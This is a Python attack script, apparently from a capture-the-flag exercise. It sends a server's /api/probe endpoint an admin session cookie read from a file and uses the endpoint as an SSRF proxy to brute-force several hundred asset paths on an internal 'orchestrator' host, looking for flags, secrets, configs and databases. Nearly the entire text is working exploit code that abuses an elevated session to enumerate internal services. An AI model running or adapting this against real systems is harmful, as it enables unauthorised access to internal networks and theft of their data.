import sys,json,urllib.request,urllib.error,concurrent.futures
sys.path.insert(0,'.')
from probe_client import token
B="http://20.207.193.56:8796"; ADMIN=open('admin_token.txt').read().strip()
names=["room","rooms","decisions","decision","boardroom","board-room","warroom","war-room","situation-room","control-room","command-center","backoffice","back-office","backroom","admin","flag","flags","real_flag","real-flag","realflag","real","secret","secrets","hq","executive","board","council","chamber","vault","sanctum","inner","the-room","room-where-it-happens","where-it-happens","real-decisions","room-of-decisions","state","status","config","index","main","app","internal-app","edge-app","backoffice-app","room-app","decisions-app","renderer","invite","manifest","routes","notes","readme","README","data","db","database"]
exts=["",".json",".txt",".html",".js",".map",".yaml",".yml",".xml"]
paths=[]
for n in names:
    for e in exts:
        paths.append("/assets/"+n+e)
paths=sorted(set(paths))
def probe(url):
    req=urllib.request.Request(B+"/api/probe",data=json.dumps({"url":url}).encode(),headers={"Content-Type":"application/json","Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req,timeout=20) as r: return r.status,r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")
    except Exception as e: return -1,str(e)
def one(p):
    st,b=probe("http://orchestrator:9000"+p)
    return p,st,b
print("paths",len(paths),flush=True)
with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for p,st,b in ex.map(one,paths):
        if st!=-1 and '"status":404' not in b and '404 Not Found' not in b:
            print("HIT",p,st,b[:300].replace("\n"," "),flush=True)
print("DONE")
